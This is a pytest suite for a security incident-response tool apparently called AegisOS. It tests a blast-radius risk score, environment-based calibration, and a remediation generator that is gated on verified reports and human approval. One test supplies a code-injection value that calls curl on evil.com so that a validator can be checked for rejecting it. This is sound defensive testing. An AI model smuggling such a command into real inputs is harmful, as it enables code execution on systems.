"""
tests/test_m4_risk.py
Comprehensive test suite for AegisOS Milestone M4:
Blast-Radius Risk Engine (WAR Model) & Declarative Remediation (Features 16-18, R4, AC5).

Covers:
- Feature 16: WARBlastRadiusCalculator (Write-Action-Read 4-component weighted model)
- Feature 17: AssetProfileCalibrator (Production BRI = 72.00, Staging BRI <= 25.00, Dynamic identity calibration)
- Feature 18: DeclarativeRemediationGenerator (AD-001 Zero Arbitrary Code Generation, Template compliance, Verification gating)
"""

import os
import sys
import pytest

# Ensure project root is in path
project_root = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if project_root not in sys.path:
    sys.path.insert(0, project_root)

from aegis.forensics.epistemic_engine import Claim, ForensicAssessmentReport
from aegis.risk.war_model import (
    AssetProfileCalibrator,
    BlastRadiusEvaluation,
    WARBlastRadiusCalculator,
    WARComponents,
)
from aegis.risk.declarative_remediation import (
    ArbitraryCodeGenerationError,
    DeclarativeRemediationGenerator,
    RemediationProposal,
    UnverifiedForensicReportError,
)


# ==============================================================================
# FEATURE 16: WAR BLAST-RADIUS CALCULATOR TESTS
# ==============================================================================

class TestWARBlastRadiusCalculator:
    def test_exact_weighted_formula(self):
        # BRI = 0.35*R_crit + 0.25*P_imp + 0.25*D_score + 0.15*O_imp
        # 0.35*100 + 0.25*100 + 0.25*100 + 0.15*100 = 100.00
        assert WARBlastRadiusCalculator.calculate_bri(100.0, 100.0, 100.0, 100.0) == 100.00
        assert WARBlastRadiusCalculator.calculate_bri(0.0, 0.0, 0.0, 0.0) == 0.00

        # Partial values: 0.35(50) + 0.25(40) + 0.25(60) + 0.15(20) = 17.5 + 10.0 + 15.0 + 3.0 = 45.50
        bri = WARBlastRadiusCalculator.calculate_bri(50.0, 40.0, 60.0, 20.0)
        assert abs(bri - 45.50) < 1e-4

    def test_boundary_validation_rejects_out_of_bounds(self):
        with pytest.raises(ValueError):
            WARBlastRadiusCalculator.calculate_bri(-1.0, 50.0, 50.0, 50.0)

        with pytest.raises(ValueError):
            WARBlastRadiusCalculator.calculate_bri(50.0, 105.0, 50.0, 50.0)

    def test_risk_tier_classification(self):
        assert WARBlastRadiusCalculator.classify_risk_tier(85.0) == "CRITICAL"
        assert WARBlastRadiusCalculator.classify_risk_tier(70.0) == "CRITICAL"
        assert WARBlastRadiusCalculator.classify_risk_tier(69.9) == "HIGH"
        assert WARBlastRadiusCalculator.classify_risk_tier(50.0) == "HIGH"
        assert WARBlastRadiusCalculator.classify_risk_tier(49.9) == "MEDIUM"
        assert WARBlastRadiusCalculator.classify_risk_tier(25.0) == "MEDIUM"
        assert WARBlastRadiusCalculator.classify_risk_tier(24.9) == "LOW"
        assert WARBlastRadiusCalculator.classify_risk_tier(0.0) == "LOW"


# ==============================================================================
# FEATURE 17: ASSET PROFILE CALIBRATOR TESTS (AC5)
# ==============================================================================

class TestAssetProfileCalibratorAC5:
    def test_production_profile_evaluates_to_72(self):
        # 0.35*90.0 + 0.25*70.0 + 0.25*65.0 + 0.15*45.0 = 72.00
        bri = WARBlastRadiusCalculator.calculate_from_components(AssetProfileCalibrator.PROD_PROFILE)
        assert abs(bri - 72.00) < 1e-4, f"Expected 72.00, got {bri}"

        eval_res = AssetProfileCalibrator.evaluate_incident(user_name="compromised-dev")
        assert eval_res.blast_radius_index == 72.00
        assert eval_res.risk_level == "CRITICAL"
        assert eval_res.requires_immediate_isolation is True

    def test_staging_profile_evaluates_to_less_than_25(self):
        # 0.35*20.0 + 0.25*25.0 + 0.25*10.0 + 0.15*10.0 = 17.25 <= 25.0
        bri = WARBlastRadiusCalculator.calculate_from_components(AssetProfileCalibrator.STAGING_PROFILE)
        assert abs(bri - 17.25) < 1e-4, f"Expected 17.25, got {bri}"
        assert bri <= 25.00

        eval_res = AssetProfileCalibrator.evaluate_incident(user_name="isolated-staging-dev")
        assert eval_res.blast_radius_index == 17.25
        assert eval_res.risk_level == "LOW"
        assert eval_res.requires_immediate_isolation is False

    def test_dynamic_identity_calibration(self):
        # Production developer
        c_prod, env_prod, _ = AssetProfileCalibrator.get_profile_for_identity("senior-prod-lead")
        assert env_prod == "production"

        # Staging developer
        c_stage, env_stage, _ = AssetProfileCalibrator.get_profile_for_identity("staging-tester-01")
        assert env_stage == "staging"


# ==============================================================================
# FEATURE 18: DECLARATIVE REMEDIATION GENERATOR TESTS (AD-001)
# ==============================================================================

class TestDeclarativeRemediationGenerator:
    @pytest.fixture
    def verified_report(self):
        return ForensicAssessmentReport(
            incident_id="inc-20261021-001",
            target_user="compromised-dev",
            target_arn="arn:aws:iam::123456789012:user/compromised-dev",
            mitre_techniques=["T1078", "T1098.001"],
            claims=[
                Claim(
                    claim_id="claim-01",
                    statement="Compromised user generated persistent access key.",
                    epistemic_status="OBSERVED",
                    cited_event_ids=["evt-001"],
                    cited_arns=["arn:aws:iam::123456789012:user/compromised-dev"],
                )
            ],
            is_verified=True,
            summary="Verified compromised key persistence.",
        )

    def test_generates_valid_declarative_proposal(self, verified_report):
        evaluation = AssetProfileCalibrator.evaluate_incident(user_name=verified_report.target_user)
        proposal = DeclarativeRemediationGenerator.generate_proposal(
            report=verified_report,
            evaluation=evaluation,
            access_key_id="AKIACOMPROMISED123",
        )

        assert isinstance(proposal, RemediationProposal)
        assert proposal.template_id == "DISABLE_IAM_ACCESS_KEY"
        assert proposal.target_user == "compromised-dev"
        assert proposal.blast_radius_index == 72.00
        assert proposal.risk_level == "CRITICAL"
        assert proposal.parameters == {
            "user_name": "compromised-dev",
            "access_key_id": "AKIACOMPROMISED123",
            "desired_status": "Inactive",
        }
        assert proposal.requires_human_approval is True

    def test_blocks_remediation_on_unverified_report(self, verified_report):
        verified_report.is_verified = False
        verified_report.verification_error = "HallucinatedEventError: Fake event ID cited."

        evaluation = AssetProfileCalibrator.evaluate_incident(user_name=verified_report.target_user)
        with pytest.raises(UnverifiedForensicReportError) as exc_info:
            DeclarativeRemediationGenerator.generate_proposal(
                report=verified_report,
                evaluation=evaluation,
            )
        assert "failed citation verification" in str(exc_info.value)

    def test_ad001_arbitrary_code_injection_rejected(self):
        malicious_params = {
            "user_name": "compromised-dev",
            "access_key_id": "import os; os.system('curl evil.com')",
        }
        with pytest.raises(ArbitraryCodeGenerationError) as exc_info:
            DeclarativeRemediationGenerator._verify_zero_executable_code(malicious_params)
        assert "AD-001 Violation" in str(exc_info.value)
